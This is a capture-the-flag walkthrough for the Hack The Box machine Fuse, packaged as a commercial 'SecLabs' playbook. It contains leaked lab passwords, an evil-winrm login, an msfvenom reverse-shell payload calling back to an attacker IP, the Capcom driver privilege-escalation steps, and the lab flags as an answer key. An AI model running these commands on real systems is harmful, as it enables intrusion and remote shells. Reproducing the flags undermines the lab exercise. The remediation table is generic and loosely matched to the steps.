# ⚡ SecLabs Playbook: Fuze

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Fuze** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Fuze` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

**This machine is the domain controller for a target domain. What is that domain?**

* **Observed Evidence / Output:** fabricorp.local

![step_01.png](./images/step_01.png)

**The software listening on port 80 leaks several user names. What is the one that starts with "p"?**

* **Observed Evidence / Output:** pmerton

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What is the password that is shared by several users on Fuse?

* **Observed Evidence / Output:** Fabricorp01

```jsx
cewl http://fuse.fabricorp.local/papercut/logs/html/index.htm -w wordlist.txt --depth 5 --min_word_length 8 --with-numbers

```

> **Assessment Query / Target Milestone:** What is the return status when trying to log in with one of these users and the password "Fabricorp01"?

* **Observed Evidence / Output:** NT_STATUS_PASSWORD_MUST_CHANGE

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What is the name of the printer connected to Fuse?

* **Observed Evidence / Output:** HP-MFT01

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What is the password leaked from the printer object?

* **Observed Evidence / Output:** $fab@s3Rv1ce$1

**Two users share the password from the printer description. One is svc-scan. What is the other?**

* **Observed Evidence / Output:** svc-print

**Over what protocol can the svc-print user get a shell?**

* **Observed Evidence / Output:** winrm

**Submit the flag located on the svc-print user's desktop.**

* **Observed Evidence / Output:** e648abcd753a63d5471001a3935254fe

![step_05.png](./images/step_05.png)

```jsx
evil-winrm -i 10.10.10.193 -u 'svc-print' -p '$fab@s3Rv1ce$1'
```

> **Assessment Query / Target Milestone:** What privilege does the svc-print user have that is dangerous and can lead to privilege escalation?

* **Observed Evidence / Output:** SeLoadDriverPrivilege

![step_06.png](./images/step_06.png)

**Submit the flag located on the administrator user's desktop.**

* **Observed Evidence / Output:** a92699ac2dbf81cba8e804bdad07a4b6

![step_07.png](./images/step_07.png)

```jsx
 msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.8 LPORT=998 -f exe -o reverse.exe
.\EopLoadDriver.exe System\CurrentControlSet\MyService C:\Windows\Temp\Capcom.sys
.\ExploitCapcom.exe
```

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
